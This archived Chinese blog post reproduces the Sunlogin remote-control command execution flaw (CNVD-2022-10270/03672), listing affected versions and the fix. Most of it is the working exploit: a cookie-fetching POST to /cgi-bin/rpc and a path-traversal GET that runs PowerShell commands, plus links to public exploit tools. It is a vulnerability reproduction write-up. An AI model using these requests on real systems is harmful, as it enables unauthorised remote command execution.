---
title: 向日葵命令执行漏洞(CNVD-2022-10270/CNVD-2022-03672)复现
author: shenghuo2
blog_name: shenghuo2's Blog
blog_url: https://blog.shenghuo2.top/
source_url: https://blog.shenghuo2.top/posts/134
published_at: '2022-04-27'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- Hugo
- FixIt
- 知识
summary: 漏洞影响的版本 向日葵个人版 for Windows <= 11.0.0.33 向日葵简约版 <= V1.0.1.43315（2021.12） https://www.cnvd.org.cn/flaw/show/CNVD-2022-03672
  https://www.cnvd.org.cn/flaw/show/CNVD...
license: 版权归原作者所有
content_hash: sha256:d57331d881aa3931c2450ebe3d2ac246483be2d559e36ca9567308675f87b38c
---

> **原文标题**：向日葵命令执行漏洞(CNVD-2022-10270/CNVD-2022-03672)复现
> **作者 / 博客**：shenghuo2（[shenghuo2's Blog](https://blog.shenghuo2.top/)）
> **原文链接**：<https://blog.shenghuo2.top/posts/134>
> **发布日期**：2022-04-27 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

警告

本文最后更新于 2023-01-27，文中内容可能已过时。

## 漏洞影响的版本

> 向日葵个人版 for Windows <= 11.0.0.33
> 向日葵简约版 <= V1.0.1.43315（2021.12）

<https://www.cnvd.org.cn/flaw/show/CNVD-2022-03672>

<https://www.cnvd.org.cn/flaw/show/CNVD-2022-10270>

修复方式 更新向日葵

## 手工复现

### 环境搭建

感谢*大爹*热心为我提供的realworld环境

### 扫描端口

[![image-20220427205757344](./images/01.png)](https://file.shenghuo2.top/typecho/202204272057370.png?size=large)

nmap扫所有端口 一般是40000以上的端口号

尝试发现64221可以使用

[![image-20220427203231820](./images/02.webp)](https://file.shenghuo2.top/typecho/202204272032862.png?size=large)

访问/cgi-bin/rpc

post传参

```
action=verify-haras
```

[![image-20220427203336124](./images/03.png)](https://file.shenghuo2.top/typecho/202204272033159.png?size=large)

得到cookie

使用burpsuite发包

```
GET /check?cmd=ping../../../windows/system32/windowspowershell/v1.0/powershell.exe+whoami HTTP/1.1
Host: 192.168.31.106:64221
Proxy-Connection: close
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
(KHTML, like Gecko) Chrome/98.0.4758.82 Safari/537.36
Accept:
text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/w
ebp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Accept-Encoding: gzip, deflate
Cookie: CID=ciiHpsOHS1UtC5ZfZMrA1gApw9htv8ph
connection: close
Accept-Language: zh-CN,zh;q=0.9
Content-Length: 4
```

[![image-20220427205718871](./images/04.webp)](https://file.shenghuo2.top/typecho/202204272057942.png?size=large)

## 工具复现

扫描：https://github.com/mrknow001/Sunlogin-rce

rce利用：https://github.com/Mr-xn/sunlogin_rce

[![image-20220427205944135](./images/05.png)](https://file.shenghuo2.top/typecho/202204272059173.png?size=large)

[![image-20220427210010426](./images/06.png)](https://file.shenghuo2.top/typecho/202204272100459.png?size=large)
